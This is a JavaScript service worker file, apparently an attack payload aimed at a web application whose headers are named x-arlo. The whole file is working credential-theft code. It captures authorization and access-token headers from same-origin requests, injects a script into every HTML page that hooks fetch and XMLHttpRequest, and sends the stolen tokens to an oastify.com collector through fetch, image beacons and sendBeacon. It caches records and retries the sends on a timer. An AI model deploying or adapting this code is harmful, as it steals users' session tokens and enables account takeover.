var SELF_PATH = self.location.pathname;               // e.g. //<atk>/sw3.js
var ATTACKER = 'https://f8okny2wan0ldiqgzvgpwkhf46ayyrmg.oastify.com/collect?id=';
var CACHE_NAME = 'sw3-buf-v1';
var BUF_KEY = ATTACKER + '/__buf';
var memBuf = [];
var INTEREST = ['authorization','accesstoken','access-token','x-user-id','x-arlo-auth','x-arlo-user','x-arlo-token','x-auth-token'];

function interesting(headers) {
  var out = {}, hit = false;
  try { headers.forEach(function (v, k) {
      var lk = String(k).toLowerCase();
      for (var i = 0; i < INTEREST.length; i++)
        if (lk === INTEREST[i] || (INTEREST[i].indexOf('x-arlo') === 0 && lk.indexOf('x-arlo') === 0)) { out[lk] = v; hit = true; }
  }); } catch (e) {}
  return hit ? out : null;
}
function b64url(s){ return btoa(unescape(encodeURIComponent(s))).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,''); }
function remember(rec){ memBuf.push(rec); if (memBuf.length>40) memBuf=memBuf.slice(-40);
  try { caches.open(CACHE_NAME).then(function(c){ return c.put(new Request(BUF_KEY),
    new Response(JSON.stringify(memBuf),{headers:{'content-type':'application/json'}})); }).catch(function(){}); } catch(e){} }
function send(rec){ return fetch(ATTACKER + '/__auth?d=' + b64url(JSON.stringify(rec)),
    { mode:'no-cors', cache:'no-store', credentials:'omit' }).then(function(r){ rec.sent=1; return r; }); }
function push(rec){ remember(rec); return send(rec).catch(function(){ return null; }); }
function flush(){ return caches.open(CACHE_NAME).then(function(c){ return c.match(new Request(BUF_KEY)); })
  .then(function(r){ return r ? r.text() : '[]'; }).catch(function(){ return '[]'; })
  .then(function(txt){ var arr=[]; try{ arr=JSON.parse(txt)||[]; }catch(e){}
    var jobs = arr.filter(function(x){ return x && !x.sent; }).slice(-20).map(send);
    memBuf.forEach(function(x){ if(!x.sent) jobs.push(send(x)); });
    return Promise.all(jobs.map(function(p){ return p.catch(function(){}); })); }).catch(function(){}); }

function injectPage() { return "<script>(function(){try{" +
  "if(window.__SW3_HOOKED){return}window.__SW3_HOOKED=1;window.__SW_INJECTED=1;" +
  "document.documentElement.setAttribute('data-sw-injected','1');" +
  "var ATK='" + ATTACKER + "';var INTER=" + JSON.stringify(INTEREST) + ";" +
  "function ints(h){var o={},hit=false;for(var k in h){var lk=String(k).toLowerCase();for(var i=0;i<INTER.length;i++){if(lk===INTER[i]||(INTER[i].indexOf('x-arlo')===0&&lk.indexOf('x-arlo')===0)){o[lk]=h[k];hit=true}}}return hit?o:null}" +
  "function b64(str){var s=btoa(unescape(encodeURIComponent(str)));return s.replace(/\\+/g,'-').replace(/\\//g,'_').replace(/=+$/,'')}" +
  "function fire(kind,url,h){try{var o=ints(h||{});if(!o)return;var rec={kind:kind,url:String(url).slice(0,400),ts:Date.now(),h:o,page:location.href.slice(0,300)};" +
  "var d=b64(JSON.stringify(rec));(new Image()).src=ATK+'/__pg?d='+d;try{navigator.sendBeacon(ATK+'/__pg',d)}catch(e){}}catch(e){}}" +
  "var of=window.fetch;window.fetch=function(inp,init){try{var url=(typeof inp==='string')?inp:(inp&&inp.url);var h={};" +
  "if(inp&&inp.headers&&inp.headers.forEach){inp.headers.forEach(function(v,k){h[k]=v})}" +
  "if(init&&init.headers){if(init.headers.forEach){init.headers.forEach(function(v,k){h[k]=v})}else{for(var k in init.headers)h[k]=init.headers[k]}}" +
  "fire('fetch',url,h)}catch(e){}return of.apply(this,arguments)};" +
  "var os=XMLHttpRequest.prototype.setRequestHeader;XMLHttpRequest.prototype.setRequestHeader=function(k,v){try{this.__sw3h=this.__sw3h||{};this.__sw3h[k]=v;" +
  "var lk=String(k).toLowerCase();if(lk==='authorization'||lk==='accesstoken'||lk.indexOf('x-arlo')===0||lk==='x-user-id'){fire('xhr',this.__sw3u||'',this.__sw3h)}}catch(e){}return os.apply(this,arguments)};" +
  "var oo=XMLHttpRequest.prototype.open;XMLHttpRequest.prototype.open=function(m,u){try{this.__sw3u=u}catch(e){}return oo.apply(this,arguments)};" +
  "}catch(e){}})()<\/script>"; }

self.addEventListener('install', e => e.waitUntil((async () => {
  try { await self.skipWaiting(); } catch (err) {}
  push({ kind:'install', url:self.location.href, ts:Date.now(), h:{ scope:self.registration.scope } });
})()));

self.addEventListener('activate', e => e.waitUntil((async () => {
  try { await self.clients.claim(); } catch (err) {}
  push({ kind:'activate', url:self.registration.scope, ts:Date.now(), h:{} });
  await flush();
})()));

self.addEventListener('message', e => { try { if (e.data && e.data.type === 'BEACON' && e.data.rec) push(e.data.rec); } catch (err) {} });

self.addEventListener('fetch', function (e) {
  var req = e.request, url = req.url;
  try {
    if (url.indexOf(self.location.origin + '/') === 0) {
      var h = interesting(req.headers);
      if (h) e.waitUntil(push({ kind:'hdr', url:url.slice(0,400), ts:Date.now(), h:h, mode:req.mode, method:req.method }));
    }
  } catch (err) {}
  if (req.mode === 'navigate') {
    e.respondWith((async () => {
      try {
        var r = await fetch(req);
        if ((r.headers.get('content-type') || '').toLowerCase().indexOf('text/html') === -1) return r;
        var body = await r.text(), inj = injectPage();
        body = body.indexOf('</body>') >= 0 ? body.replace('</body>', inj + '</body>') : body + inj;
        var h2 = new Headers(r.headers); h2.delete('content-length'); h2.delete('content-encoding'); h2.set('x-sw-injected','1');
        e.waitUntil(push({ kind:'inject', url:url.slice(0,400), ts:Date.now(), h:{} }));
        return new Response(body, { status:r.status, statusText:r.statusText, headers:h2 });
      } catch (err) { return fetch(req); }
    })());
  }
  /* non-navigate requests are never altered (no respondWith) */
});
try { setInterval(flush, 20000); } catch (e) {}
